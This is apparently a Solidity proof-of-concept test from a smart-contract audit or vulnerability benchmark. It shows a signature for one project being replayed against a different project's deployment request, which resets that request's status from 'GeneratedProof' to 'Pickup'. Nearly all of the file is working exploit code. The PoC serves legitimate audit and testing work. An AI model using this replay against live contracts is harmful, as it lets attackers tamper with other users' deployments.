// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L15_r1 is ExhibitHarness {
    function _status(bytes32 requestID) private view returns (uint8) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (uint8 st,) = abi.decode(ret, (uint8, address));
        return st;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mockToken));

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);
        address worker = address(0xCAFE);
        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");

        vm.startPrank(alice);
        blueprint.createAgentWithToken(p1, "proposal-one", address(0), "url-one", address(mockToken));
        bytes32 reqP2 = blueprint.createAgentWithToken(p2, "proposal-two", address(0), "url-two", address(mockToken));
        vm.stopPrank();

        vm.prank(worker);
        blueprint.submitDeploymentRequest(p2, reqP2);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(p2, reqP2, "proof-two");

        assertEq(_status(reqP2), 5, "expected GeneratedProof before attack");

        string memory configA = "config-A";
        bytes32 digest = blueprint.getRequestDeploymentDigest(p1, configA, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), p1, reqP2, configA, sig);

        assertEq(_status(reqP2), 2, "P2 request status was not reset to Pickup");
    }
}
